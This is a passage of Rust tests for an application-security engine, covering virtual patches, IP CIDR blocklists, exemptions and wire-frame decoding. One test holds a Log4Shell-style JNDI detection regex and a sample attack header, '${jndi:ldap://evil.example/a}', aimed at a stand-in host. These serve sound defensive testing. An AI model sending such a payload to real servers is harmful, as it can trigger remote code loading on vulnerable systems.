    let multi_mb = format!("SELECT /* {} */ 1", "z".repeat(4 * 1024 * 1024));
    let oob_res = engine.evaluate_sink(
        None,
        &SinkPayload::Sql {
            dialect: SqlDialect::MySql,
            query: multi_mb,
            parameterized: false,
        },
    );
    assert_eq!(oob_res.action, VerdictAction::FailOpenBudget);
}

#[test]
fn gw_crit_01_structural_entry_patches_resist_large_header_starvation_and_preserve_priority() {
    let mut policy = AppSecPolicy::default_compatible();
    // Rule 0 (higher priority): scans Headers + Query + Param (like a Log4Shell virtual patch).
    policy.virtual_patches.push(VirtualPatchRule {
        id: "vp.header.jndi".to_string(),
        ioa_id: "IOA-APP-VP-JNDI".to_string(),
        enabled: true,
        route_prefix: None,
        method: None,
        targets: vec![PatchTarget::Header, PatchTarget::Query, PatchTarget::Param],
        literals: vec!["${jndi:".to_string()],
        dfa_pattern: Some(r"(?i)\$\{jndi:(ldap|rmi)://".to_string()),
        block_in_compatible: true,
        http_status: 403,
    });
    // Rule 1 (lower priority): route_prefix-scoped Path/Query virtual patch.
    policy.virtual_patches.push(VirtualPatchRule {
        id: "vp.admin.path_query".to_string(),
        ioa_id: "IOA-APP-VP-ADMIN".to_string(),
        enabled: true,
        route_prefix: Some("/api/admin".to_string()),
        method: None,
        targets: vec![PatchTarget::Path, PatchTarget::Query],
        literals: vec!["debug_shell".to_string()],
        dfa_pattern: Some(r"debug_shell".to_string()),
        block_in_compatible: true,
        http_status: 403,
    });

    let engine = Engine::new(policy).unwrap();

    // Build 60 KiB of benign headers (exceeds 50_000 fuel budget if scanned first!).
    let padded_headers: Vec<(String, String)> = (0..15)
        .map(|i| (format!("X-Benign-Pad-{i}"), "A".repeat(4_096)))
        .collect();

    // 1. Path match on Rule 1 MUST NOT be starved by 60 KiB benign headers scanned by Rule 0.
    let mut req_path = req_with_params(&[]);
    req_path.path = "/api/admin/debug_shell".to_string();
    req_path.route = "/api/admin/debug_shell".to_string();
    req_path.headers = padded_headers.clone();
    let path_res = engine.check_entry(&req_path);
    assert_eq!(path_res.action, VerdictAction::BlockRequest);
    assert_eq!(path_res.rule_id, "vp.admin.path_query");

    // 2. Query match on Rule 1 MUST NOT be starved by 60 KiB benign headers scanned by Rule 0.
    let mut req_query = req_with_params(&[]);
    req_query.path = "/api/admin/console".to_string();
    req_query.route = "/api/admin/console".to_string();
    req_query.query = "mode=debug_shell".to_string();
    req_query.headers = padded_headers;
    let query_res = engine.check_entry(&req_query);
    assert_eq!(query_res.action, VerdictAction::BlockRequest);
    assert_eq!(query_res.rule_id, "vp.admin.path_query");

    // 3. Deterministic rule priority is preserved: when both Rule 0 (Header) and Rule 1 (Path)
    // match within fuel budget, higher-priority Rule 0 wins!
    let mut req_both = req_with_params(&[]);
    req_both.path = "/api/admin/debug_shell".to_string();
    req_both.route = "/api/admin/debug_shell".to_string();
    req_both.headers = vec![(
        "User-Agent".to_string(),
        "${jndi:ldap://evil.example/a}".to_string(),
    )];
    let both_res = engine.check_entry(&req_both);
    assert_eq!(both_res.action, VerdictAction::BlockRequest);
    assert_eq!(
        both_res.rule_id, "vp.header.jndi",
        "earlier policy rule matching on Header must preserve deterministic priority over later Path rule"
    );
}

#[test]
fn blocked_client_cidrs_4096_entries_o_log_n_under_min_fuel_budget() {
    let mut policy = AppSecPolicy::default_compatible();
    policy.fuel_budget = MIN_FUEL_BUDGET;
    // Generate 4,096 non-adjacent /32 entries (2,048 IPv4 + 2,048 IPv6) so merging cannot
    // collapse them and binary search exercises the full depth.
    for i in 0..2_048u32 {
        let octet2 = (i / 128) as u8;
        let octet3 = ((i % 128) * 2) as u8;
        policy
            .blocked_client_cidrs
            .push(format!("198.18.{octet2}.{octet3}"));
    }
    for i in 0..2_048u32 {
        policy
            .blocked_client_cidrs
            .push(format!("2001:db8:beef::{:x}/128", i * 2));
    }
    assert_eq!(policy.blocked_client_cidrs.len(), MAX_BLOCKED_CLIENT_CIDRS);

    let engine = Engine::new(policy).expect("4,096 valid CIDRs must compile");

    // Probe first, middle, and last IPv4 entries, plus an adjacent non-blocked miss.
    for ip in ["198.18.0.0", "198.18.8.0", "198.18.15.254"] {
        let req = RequestContext {
            client_ip: ip.to_string(),
            client_ip_trust: ClientIpTrust::DirectSocket,
            path: "/api/v1/login".to_string(),
            ..Default::default()
        };
        let res = engine.check_entry(&req);
        assert_eq!(res.action, VerdictAction::BlockRequest, "ip={ip}");
        assert_eq!(res.http_status, 403);
        assert_eq!(res.class_uid, OCSF_CLASS_ENTRY_PATCH);
        assert_eq!(res.rule_id, "appsec.client_ip_blocked");
        assert_eq!(res.ioa_id, "IOA-APP-IPBLOCK-001");
        assert_eq!(res.category, "client_ip_blocklist");
        assert!(
            res.fuel_consumed <= 16,
            "O(log N) lookup fuel must stay <= 16, got {}",
            res.fuel_consumed
        );
    }

    // Odd last octet is strictly between non-adjacent even entries -> Allow, zero FailOpenBudget.
    let miss_v4 = RequestContext {
        client_ip: "198.18.15.253".to_string(),
        client_ip_trust: ClientIpTrust::DirectSocket,
        ..Default::default()
    };
    let miss_v4_res = engine.check_client_ip(&miss_v4);
    assert_eq!(miss_v4_res.action, VerdictAction::Allow);
    assert!(miss_v4_res.fuel_consumed <= 16);

    // Probe IPv6 first/last hits and miss under MIN_FUEL_BUDGET.
    for ip in ["2001:db8:beef::0", "2001:db8:beef::ffe"] {
        let req = RequestContext {
            client_ip: ip.to_string(),
            client_ip_trust: ClientIpTrust::TrustedProxy,
            ..Default::default()
        };
        let res = engine.check_entry(&req);
        assert_eq!(res.action, VerdictAction::BlockRequest, "ip={ip}");
        assert!(res.fuel_consumed <= 16);
    }
    let miss_v6 = RequestContext {
        client_ip: "2001:db8:beef::fff".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        ..Default::default()
    };
    assert_eq!(
        engine.check_client_ip(&miss_v6).action,
        VerdictAction::Allow
    );

    // Also test a pure 4,096 non-adjacent IPv4 table (maximum single-table binary search depth).
    let mut full_v4_policy = AppSecPolicy::default_compatible();
    full_v4_policy.fuel_budget = MIN_FUEL_BUDGET;
    for i in 0..MAX_BLOCKED_CLIENT_CIDRS as u32 {
        let b1 = (i / 128) as u8;
        let b2 = ((i % 128) * 2) as u8;
        full_v4_policy
            .blocked_client_cidrs
            .push(format!("198.18.{b1}.{b2}/32"));
    }
    let full_v4_engine = Engine::new(full_v4_policy).expect("4,096 IPv4 entries must compile");
    let last_hit = RequestContext {
        client_ip: "198.18.31.254".to_string(),
        client_ip_trust: ClientIpTrust::DirectSocket,
        ..Default::default()
    };
    let res = full_v4_engine.check_client_ip(&last_hit);
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert!(
        res.fuel_consumed <= 16,
        "4,096-entry IPv4 lookup must consume <= 16 fuel, got {}",
        res.fuel_consumed
    );
}

#[test]
fn blocked_client_cidrs_compile_rejects_invalid_and_catch_all_entries_fail_closed() {
    // 4,097 entries rejected.
    let mut too_many = AppSecPolicy::default_compatible();
    for i in 0..=MAX_BLOCKED_CLIENT_CIDRS {
        let a = (i / 256) as u8;
        let b = (i % 256) as u8;
        too_many
            .blocked_client_cidrs
            .push(format!("198.18.{a}.{b}/32"));
    }
    assert!(
        Engine::new(too_many).is_err(),
        "4,097 blocked_client_cidrs entries must be rejected"
    );

    let invalid_cases = [
        "",
        " ",
        " 198.51.100.1",
        "198.51.100.1 ",
        "198.51.100.0 /24",
        "198.51.100.0/ 24",
        "not-an-ip",
        "198.51.100.999",
        "198.51.100.0/",
        "198.51.100.0/+24",
        "198.51.100.0/-1",
        "198.51.100.0/33",
        "198.51.100.0/24/1",
        "0.0.0.0/0",
        "198.51.100.0/0",
        "::/0",
        "2001:db8::/0",
        "2001:db8::/129",
        "::ffff:0.0.0.0/96",
        "::ffff:0:0/96",
        "::ffff:1.2.3.4/80",
        "::ffff:198.51.100.1/95",
        "::/80",
        "::/64",
        "::fffe:0:0/95",
        "fe80::1%eth0",
        "fe80::1%eth0/64",
        "[2001:db8::1]",
    ];

    for bad in invalid_cases {
        let mut policy = AppSecPolicy::default_compatible();
        policy.blocked_client_cidrs.push(bad.to_string());
        assert!(
            Engine::new(policy).is_err(),
            "invalid/catch-all CIDR `{bad}` must be rejected fail-closed"
        );
    }

    // Split catch-all covering entire IPv4 space must also be rejected fail-closed.
    let mut split_v4 = AppSecPolicy::default_compatible();
    split_v4.blocked_client_cidrs = vec!["0.0.0.0/1".to_string(), "128.0.0.0/1".to_string()];
    assert!(
        Engine::new(split_v4).is_err(),
        "split 0.0.0.0/1 + 128.0.0.0/1 catch-all must be rejected fail-closed"
    );

    // Mixed native IPv4 + IPv4-mapped IPv6 split catch-all must also be rejected.
    let mut mixed_split = AppSecPolicy::default_compatible();
    mixed_split.blocked_client_cidrs =
        vec!["0.0.0.0/1".to_string(), "::ffff:128.0.0.0/97".to_string()];
    assert!(
        Engine::new(mixed_split).is_err(),
        "mixed split catch-all covering all IPv4 must be rejected fail-closed"
    );
}

#[test]
fn blocked_client_cidrs_ipv4_mapped_ipv6_bidirectional_normalization_and_interval_merge() {
    // 1. Policy has IPv4 CIDR -> IPv4-mapped IPv6 client IP matches and canonicalizes to IPv4.
    let mut policy_v4 = AppSecPolicy::default_compatible();
    policy_v4.blocked_client_cidrs = vec![
        "198.51.100.0/25".to_string(),
        "198.51.100.128/25".to_string(), // adjacent -> merges into /24
        "198.51.100.7".to_string(),      // overlapping bare IP
    ];
    let engine_v4 = Engine::new(policy_v4).unwrap();

    let mapped_req = RequestContext {
        client_ip: "::ffff:198.51.100.7".to_string(),
        client_ip_trust: ClientIpTrust::DirectSocket,
        ..Default::default()
    };
    let res = engine_v4.check_entry(&mapped_req);
    assert_eq!(res.action, VerdictAction::BlockRequest);
    assert_eq!(res.evidence, "198.51.100.7");
    assert!(res.detail.contains("198.51.100.7"));
    assert!(res.detail.contains("direct_socket"));

    // Address in second adjacent half also matches after merge.
    let second_half = RequestContext {
        client_ip: "198.51.100.200".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        ..Default::default()
    };
    assert_eq!(
        engine_v4.check_entry(&second_half).action,
        VerdictAction::BlockRequest
    );

    // 2. Policy has IPv4-mapped IPv6 CIDR (`::ffff:198.51.100.0/120`) and bare mapped IP ->
    // plain IPv4 client IP matches!
    let mut policy_mapped = AppSecPolicy::default_compatible();
    policy_mapped.blocked_client_cidrs = vec![
        "::ffff:198.51.100.0/120".to_string(),
        "::ffff:203.0.113.55".to_string(),
    ];
    let engine_mapped = Engine::new(policy_mapped).unwrap();

    let v4_in_cidr = RequestContext {
        client_ip: "198.51.100.7".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        ..Default::default()
    };
    let res_cidr = engine_mapped.check_entry(&v4_in_cidr);
    assert_eq!(res_cidr.action, VerdictAction::BlockRequest);
    assert_eq!(res_cidr.evidence, "198.51.100.7");
    assert!(res_cidr.detail.contains("trusted_proxy"));
    assert!(res_cidr.detail.contains("::ffff:198.51.100.0/120"));

    let v4_bare = RequestContext {
        client_ip: "203.0.113.55".to_string(),
        client_ip_trust: ClientIpTrust::DirectSocket,
        ..Default::default()
    };
    assert_eq!(
        engine_mapped.check_client_ip(&v4_bare).action,
        VerdictAction::BlockRequest
    );

    let v4_outside = RequestContext {
        client_ip: "198.51.101.7".to_string(),
        client_ip_trust: ClientIpTrust::DirectSocket,
        ..Default::default()
    };
    assert_eq!(
        engine_mapped.check_client_ip(&v4_outside).action,
        VerdictAction::Allow
    );
}

#[test]
fn blocked_client_cidrs_trust_gate_modes_exemptions_overrides_and_vpatch_independence() {
    let mut policy = AppSecPolicy::default_compatible();
    policy.blocked_client_cidrs = vec!["198.51.100.0/24".to_string()];
    // Disable virtual_patches explicitly to verify R1-MED-04 independence!
    policy.sinks.virtual_patches = false;
    let engine = Engine::new(policy.clone()).unwrap();

    // 1. Untrusted NEVER blocks even when client_ip is inside blocked_client_cidrs.
    let untrusted = RequestContext {
        client_ip: "198.51.100.7".to_string(),
        peer_ip: "10.0.0.5".to_string(),
        client_ip_trust: ClientIpTrust::Untrusted,
        path: "/api/v1/orders".to_string(),
        ..Default::default()
    };
    assert_eq!(
        engine.check_client_ip(&untrusted).action,
        VerdictAction::Allow
    );
    assert_eq!(engine.check_entry(&untrusted).action, VerdictAction::Allow);

    // 2. DirectSocket and TrustedProxy block (403, OCSF 6003) even with virtual_patches = false.
    for trust in [ClientIpTrust::DirectSocket, ClientIpTrust::TrustedProxy] {
        let req = RequestContext {
            client_ip: "198.51.100.7".to_string(),
            client_ip_trust: trust,
            path: "/api/v1/orders".to_string(),
            ..Default::default()
        };
        let res = engine.check_entry(&req);
        assert_eq!(res.action, VerdictAction::BlockRequest);
        assert_eq!(res.http_status, 403);
        assert_eq!(res.class_uid, OCSF_CLASS_ENTRY_PATCH);
        assert_eq!(res.rule_id, "appsec.client_ip_blocked");
        assert_eq!(res.ioa_id, "IOA-APP-IPBLOCK-001");
        assert_eq!(res.category, "client_ip_blocklist");
        assert_eq!(res.enforcement_action, "block_request");

        // Verify 64-byte VerdictWire fits rule_id and ioa_id cleanly without truncation.
        let wire = VerdictWire::from_eval_result(&res);
        assert_eq!(wire.rule_id_str(), "appsec.client_ip_blocked");
        assert_eq!(wire.ioa_id_str(), "IOA-APP-IPBLOCK-001");
        assert_ne!(wire.flags & VERDICT_FLAG_SHOULD_BLOCK, 0);
        assert_ne!(wire.flags & VERDICT_FLAG_EMIT_EVENT, 0);
    }

    // 3. ObserveOnly returns AuditWouldBlock (`would_block`, HTTP 200, category `client_ip_blocklist`).
    let mut observe = policy.clone();
    observe.mode = AppProtectionMode::ObserveOnly;
    let observe_engine = Engine::new(observe).unwrap();
    let trusted_req = RequestContext {
        client_ip: "198.51.100.7".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        path: "/api/v1/orders".to_string(),
        ..Default::default()
    };
    let obs_res = observe_engine.check_entry(&trusted_req);
    assert_eq!(obs_res.action, VerdictAction::AuditWouldBlock);
    assert_eq!(obs_res.http_status, 200);
    assert_eq!(obs_res.enforcement_action, "would_block");
    assert_eq!(obs_res.category, "client_ip_blocklist");
    assert_eq!(obs_res.rule_id, "appsec.client_ip_blocked");

    // 4. ExemptionRule by route_prefix (`/healthz`) and by target_prefix (`198.51.100.42`).
    let mut exempt_policy = policy.clone();
    exempt_policy.sinks.virtual_patches = true;
    exempt_policy.virtual_patches.push(VirtualPatchRule {
        id: "vp.probe.block".to_string(),
        ioa_id: "IOA-APP-VP-TEST".to_string(),
        enabled: true,
        route_prefix: None,
        method: None,
        targets: vec![PatchTarget::Query],
        literals: vec!["badtoken".to_string()],
        dfa_pattern: None,
        block_in_compatible: true,
        http_status: 403,
    });
    exempt_policy.exemptions.push(ExemptionRule {
        rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
        route_prefix: Some("/healthz".to_string()),
        target_prefix: None,
    });
    exempt_policy.exemptions.push(ExemptionRule {
        rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
        route_prefix: None,
        target_prefix: Some("198.51.100.42".to_string()),
    });
    let exempt_engine = Engine::new(exempt_policy).unwrap();

    // Exempt route allows blocked IP...
    let health_req = RequestContext {
        client_ip: "198.51.100.7".to_string(),
        client_ip_trust: ClientIpTrust::DirectSocket,
        path: "/healthz".to_string(),
        route: "/healthz".to_string(),
        ..Default::default()
    };
    assert_eq!(
        exempt_engine.check_entry(&health_req).action,
        VerdictAction::Allow
    );

    // ...and when client IP is exempt, entry virtual patches still evaluate!
    let mut health_with_vpatch = health_req;
    health_with_vpatch.query = "q=badtoken".to_string();
    let vpatch_res = exempt_engine.check_entry(&health_with_vpatch);
    assert_eq!(vpatch_res.action, VerdictAction::BlockRequest);
    assert_eq!(vpatch_res.rule_id, "vp.probe.block");

    // Exempt target_prefix (`198.51.100.42`) allows on non-exempt route, while `.43` still blocks.
    let target_exempt = RequestContext {
        client_ip: "198.51.100.42".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        path: "/api/v1/orders".to_string(),
        ..Default::default()
    };
    assert_eq!(
        exempt_engine.check_entry(&target_exempt).action,
        VerdictAction::Allow
    );
    let non_exempt = RequestContext {
        client_ip: "198.51.100.43".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        path: "/api/v1/orders".to_string(),
        ..Default::default()
    };
    assert_eq!(
        exempt_engine.check_entry(&non_exempt).action,
        VerdictAction::BlockRequest
    );

    // 5. detector_modes overrides: AuditOnly and Disabled.
    let mut audit_override = policy.clone();
    audit_override.runtime_overrides.detector_modes = BTreeMap::from([(
        "appsec.client_ip_blocked".to_string(),
        DetectorOverride::AuditOnly,
    )]);
    let audit_engine = Engine::new(audit_override).unwrap();
    let audit_res = audit_engine.check_entry(&trusted_req);
    assert_eq!(audit_res.action, VerdictAction::AuditWouldBlock);
    assert_eq!(audit_res.enforcement_action, "audit");
    assert_eq!(audit_res.http_status, 200);

    let mut disabled_override = policy;
    disabled_override.runtime_overrides.detector_modes = BTreeMap::from([(
        "appsec.client_ip_blocked".to_string(),
        DetectorOverride::Disabled,
    )]);
    let disabled_engine = Engine::new(disabled_override).unwrap();
    assert_eq!(
        disabled_engine.check_entry(&trusted_req).action,
        VerdictAction::Allow
    );
}

#[test]
fn tlv_peer_ip_and_client_ip_trust_round_trip_is_present_and_validation() {
    // 1. `RequestContext::is_present()` MUST return true when ONLY `peer_ip` is set (R1-HIGH-02).
    assert!(!RequestContext::default().is_present());
    let peer_only = RequestContext {
        peer_ip: "10.20.30.40".to_string(),
        ..Default::default()
    };
    assert!(peer_only.is_present());

    // Round-trip EvalLexicalSink with ONLY `peer_ip` set -> `request` MUST remain `Some(...)`.
    let eval_frame = encode_eval_frame(
        Some(&peer_only),
        &SinkPayload::CommandExec {
            program: "/bin/echo".to_string(),
            args: vec!["hi".to_string()],
            via_shell: false,
        },
    );
    assert_eq!(&eval_frame[0..4], WIRE_MAGIC);
    assert_eq!(eval_frame[4], WIRE_VERSION);
    match decode_frame(&eval_frame).expect("valid eval frame") {
        DecodedFrame::EvalLexicalSink { request, .. } => {
            let decoded_req = request.expect("peer_ip-only request context must be preserved");
            assert_eq!(decoded_req.peer_ip, "10.20.30.40");
            assert_eq!(decoded_req.client_ip_trust, ClientIpTrust::Untrusted);
        }
        other => panic!("unexpected frame: {other:?}"),
    }

    // 2. CheckEntry round-trip with TAG_PEER_IP and TAG_CLIENT_IP_TRUST for both trusted variants.
    for trust in [ClientIpTrust::DirectSocket, ClientIpTrust::TrustedProxy] {
        let req = RequestContext {
            client_ip: "198.51.100.7".to_string(),
            peer_ip: "10.0.0.5".to_string(),
            client_ip_trust: trust,
            method: "GET".to_string(),
            path: "/api/items".to_string(),
            ..Default::default()
        };
        let frame = encode_check_entry_frame(&req);
        assert_eq!(frame[4], WIRE_VERSION);
        match decode_frame(&frame).expect("valid check_entry frame") {
            DecodedFrame::CheckEntry { request, .. } => {
                assert_eq!(request.client_ip, "198.51.100.7");
                assert_eq!(request.peer_ip, "10.0.0.5");
                assert_eq!(request.client_ip_trust, trust);
            }
            other => panic!("unexpected frame: {other:?}"),
        }

        // Verify evaluate_wire applies client IP blocklist through CheckEntry frame.
        let mut policy = AppSecPolicy::default_compatible();
        policy.blocked_client_cidrs = vec!["198.51.100.0/24".to_string()];
        let engine = Engine::new(policy).unwrap();
        let res = engine.evaluate_wire(&frame).unwrap();
        assert_eq!(res.action, VerdictAction::BlockRequest);
        assert_eq!(res.rule_id, "appsec.client_ip_blocked");
    }

    // 3. Untrusted client_ip_trust omits TAG_CLIENT_IP_TRUST on encode; explicit 0 byte decodes ok.
    let untrusted_frame = encode_check_entry_frame(&peer_only);
    // Header (10B) + 1 TLV (TAG_PEER_IP): tlv_count == 1.
    assert_eq!(
        u16::from_be_bytes([untrusted_frame[8], untrusted_frame[9]]),
        1
    );
    assert_eq!(untrusted_frame[10], TAG_PEER_IP);

    // Helper to build raw single-TLV CheckEntry frame with TAG_CLIENT_IP_TRUST.
    let build_trust_frame = |trust_payload: &[u8]| -> Vec<u8> {
        let mut buf = Vec::new();
        buf.extend_from_slice(WIRE_MAGIC);
        buf.push(WIRE_VERSION);
        buf.push(FrameKind::CheckEntry.as_u8());
        buf.extend_from_slice(&0u16.to_be_bytes());
        buf.extend_from_slice(&2u16.to_be_bytes()); // tlv_count = 2
        buf.push(TAG_CLIENT_IP);
        buf.extend_from_slice(&12u32.to_be_bytes());
        buf.extend_from_slice(b"198.51.100.7");
        buf.push(TAG_CLIENT_IP_TRUST);
        buf.extend_from_slice(&(trust_payload.len() as u32).to_be_bytes());
        buf.extend_from_slice(trust_payload);
        buf
    };

    // Explicit `0` decodes to ClientIpTrust::Untrusted.
    match decode_frame(&build_trust_frame(&[0])).expect("explicit 0 is valid") {
        DecodedFrame::CheckEntry { request, .. } => {
            assert_eq!(request.client_ip_trust, ClientIpTrust::Untrusted);
        }
        other => panic!("unexpected frame: {other:?}"),
    }

    // Invalid trust discriminants and lengths MUST be rejected.
    assert!(decode_frame(&build_trust_frame(&[3])).is_err());
    assert!(decode_frame(&build_trust_frame(&[0xff])).is_err());
    assert!(decode_frame(&build_trust_frame(&[])).is_err());
    assert!(decode_frame(&build_trust_frame(&[1, 0])).is_err());

    // 4. Backward-compatible serde deserialization without new fields.
    let legacy_policy = AppSecPolicy::from_json_str(r#"{"version":2,"mode":"compatible"}"#)
        .expect("legacy policy json without blocked_client_cidrs must parse");
    assert!(legacy_policy.blocked_client_cidrs.is_empty());

    assert_eq!(ClientIpTrust::from_u8(0), Some(ClientIpTrust::Untrusted));
    assert_eq!(ClientIpTrust::from_u8(1), Some(ClientIpTrust::DirectSocket));
    assert_eq!(ClientIpTrust::from_u8(2), Some(ClientIpTrust::TrustedProxy));
    assert_eq!(ClientIpTrust::from_u8(3), None);
    assert!(!ClientIpTrust::Untrusted.is_trusted());
    assert!(ClientIpTrust::DirectSocket.is_trusted());
    assert!(ClientIpTrust::TrustedProxy.is_trusted());
    assert_eq!(ClientIpTrust::Untrusted.as_str(), "untrusted");
    assert_eq!(ClientIpTrust::DirectSocket.as_str(), "direct_socket");
    assert_eq!(ClientIpTrust::TrustedProxy.as_str(), "trusted_proxy");
}

#[test]
fn r2b_high_01_audit_only_ip_block_does_not_shadow_enforcing_virtual_patch() {
    let mut policy = AppSecPolicy::default_compatible();
    policy.blocked_client_cidrs = vec!["198.51.100.0/24".to_string()];
    policy.runtime_overrides.detector_modes = BTreeMap::from([(
        "appsec.client_ip_blocked".to_string(),
        DetectorOverride::AuditOnly,
    )]);
    policy.virtual_patches.push(VirtualPatchRule {
        id: "vp.r2b.block".to_string(),
        ioa_id: "IOA-APP-VP-R2B".to_string(),
        enabled: true,
        route_prefix: Some("/admin".to_string()),
        method: None,
        targets: vec![PatchTarget::Query],
        literals: vec!["exploit_payload".to_string()],
        dfa_pattern: None,
        block_in_compatible: true,
        http_status: 403,
    });
    let engine = Engine::new(policy).unwrap();

    // 1. Blocked IP under AuditOnly + enforcing virtual patch hit -> BlockRequest (403, virtual patch)!
    let attack_req = RequestContext {
        client_ip: "198.51.100.7".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        method: "GET".to_string(),
        path: "/admin/users".to_string(),
        route: "/admin/users".to_string(),
        query: "q=exploit_payload".to_string(),
        ..Default::default()
    };
    let entry_res = engine.check_entry(&attack_req);
    assert_eq!(entry_res.action, VerdictAction::BlockRequest);
    assert_eq!(entry_res.http_status, 403);
    assert_eq!(entry_res.rule_id, "vp.r2b.block");
    assert_eq!(entry_res.category, "virtual_patch");

    // 2. Direct `check_entry_patches` evaluates only virtual patches (not IP blocklist).
    let patch_only_res = engine.check_entry_patches(&attack_req);
    assert_eq!(patch_only_res.action, VerdictAction::BlockRequest);
    assert_eq!(patch_only_res.rule_id, "vp.r2b.block");

    // 3. Blocked IP under AuditOnly + NO virtual patch hit -> returns IP AuditWouldBlock (200).
    let benign_from_blocked_ip = RequestContext {
        client_ip: "198.51.100.7".to_string(),
        client_ip_trust: ClientIpTrust::TrustedProxy,
        method: "GET".to_string(),
        path: "/admin/users".to_string(),
        route: "/admin/users".to_string(),
        query: "q=normal".to_string(),
        ..Default::default()
    };
    let audit_res = engine.check_entry(&benign_from_blocked_ip);
    assert_eq!(audit_res.action, VerdictAction::AuditWouldBlock);
    assert_eq!(audit_res.http_status, 200);
    assert_eq!(audit_res.rule_id, "appsec.client_ip_blocked");
    assert_eq!(audit_res.enforcement_action, "audit");
    assert_eq!(
        engine.check_entry_patches(&benign_from_blocked_ip).action,
        VerdictAction::Allow
    );
}

#[test]
fn r2b_med_03_split_native_ipv6_catch_all_rejected_fail_closed() {
    use core::net::Ipv6Addr;

    let mut split_v6_cidrs = Vec::with_capacity(96);
    // Cover `[0, IPV4_MAPPED_START - 1]` (`0000:...:0000:0:0` .. `0000:...:fffe:ffff:ffff`) in 16 CIDRs.
    for k in 0..16u32 {
        let hextet: u16 = if k == 0 { 0 } else { u16::MAX << (16 - k) };
        let base = u128::from(hextet) << 32;
        split_v6_cidrs.push(format!("{}/{}", Ipv6Addr::from(base), 81 + k));
    }
    // Cover `[IPV4_MAPPED_END + 1, u128::MAX]` (`::1:0:0:0` .. `ffff:...`) in 80 CIDRs.
    for bit in 48..128u32 {
        let base = 1u128 << bit;
        split_v6_cidrs.push(format!("{}/{}", Ipv6Addr::from(base), 128 - bit));
    }
    assert_eq!(split_v6_cidrs.len(), 96);

    // Complete split native IPv6 catch-all MUST be rejected fail-closed!
    let mut full_split = AppSecPolicy::default_compatible();
    full_split.blocked_client_cidrs = split_v6_cidrs.clone();
    let err = Engine::new(full_split)
        .expect_err("split native IPv6 catch-all covering all non-mapped v6 must fail closed");
    assert!(
        err.contains("IPv6"),
        "expected IPv6 catch-all error, got: {err}"
    );

    // Dropping a single CIDR leaves native IPv6 space incomplete and compiles cleanly.
    let mut partial_v6 = AppSecPolicy::default_compatible();
    partial_v6.blocked_client_cidrs = split_v6_cidrs[..95].to_vec();
    assert!(
        Engine::new(partial_v6).is_ok(),
        "non-catch-all subset of native IPv6 CIDRs must still compile"
    );
}

#[test]
fn r2b_med_04_client_ip_exemption_exact_ip_cidr_and_delimited_prefix_only() {
    let mut policy = AppSecPolicy::default_compatible();
    policy.blocked_client_cidrs = vec![
        "198.51.100.0/24".to_string(),
        "203.0.113.0/24".to_string(),
        "2001:db8::/32".to_string(),
        "2001:db80::/32".to_string(),
    ];
    policy.exemptions = vec![
        // 1. Bare IP: exact IP equality ONLY (must NOT exempt `.10` or `.100`!).
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("198.51.100.1".to_string()),
        },
        // 2. Bare IPv4-mapped IPv6: canonicalizes to IPv4 exact match.
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("::ffff:198.51.100.2".to_string()),
        },
        // 3. IPv4 CIDR (`198.51.100.16..=198.51.100.31`) + IPv4-mapped CIDR (`::ffff:198.51.100.32/124`).
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("198.51.100.16/28".to_string()),
        },
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("::ffff:198.51.100.32/124".to_string()),
        },
        // Invalid `::ffff:` prefix < 96 MUST be rejected (exempts nothing).
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("::ffff:198.51.100.64/80".to_string()),
        },
        // 4. Trailing-dot explicit octet prefix (`203.0.113.`) and trailing-colon hextet prefix (`2001:db8:`).
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("203.0.113.".to_string()),
        },
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("2001:db8:".to_string()),
        },
        // 5. Non-delimited partial prefix (`198.51.10` / `2001:db8`) MUST NOT exempt!
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("198.51.10".to_string()),
        },
        ExemptionRule {
            rule_or_detector_id: Some("appsec.client_ip_blocked".to_string()),
            route_prefix: None,
            target_prefix: Some("2001:db8".to_string()),
        },
    ];
    let engine = Engine::new(policy).unwrap();

    let eval_ip = |ip: &str| {
        engine
            .check_client_ip(&RequestContext {
                client_ip: ip.to_string(),
                client_ip_trust: ClientIpTrust::TrustedProxy,
                ..Default::default()
            })
            .action
    };

    // Exact bare IP exemption matches ONLY `.1` (and mapped `::ffff:198.51.100.1`), NOT `.10` or `.100`!
    assert_eq!(eval_ip("198.51.100.1"), VerdictAction::Allow);
    assert_eq!(eval_ip("::ffff:198.51.100.1"), VerdictAction::Allow);
    assert_eq!(eval_ip("198.51.100.10"), VerdictAction::BlockRequest);
    assert_eq!(eval_ip("198.51.100.100"), VerdictAction::BlockRequest);
    assert_eq!(eval_ip("::ffff:198.51.100.10"), VerdictAction::BlockRequest);

    // Mapped bare IP exemption canonicalizes to IPv4 exact match (must NOT prefix-match `.200`).
    assert_eq!(eval_ip("198.51.100.2"), VerdictAction::Allow);
    assert_eq!(eval_ip("198.51.100.200"), VerdictAction::BlockRequest);

    // CIDR exemptions (`/28` and mapped `/124`) enforce exact range bounds.
    assert_eq!(eval_ip("198.51.100.16"), VerdictAction::Allow);
    assert_eq!(eval_ip("198.51.100.31"), VerdictAction::Allow);
    assert_eq!(eval_ip("198.51.100.15"), VerdictAction::BlockRequest);
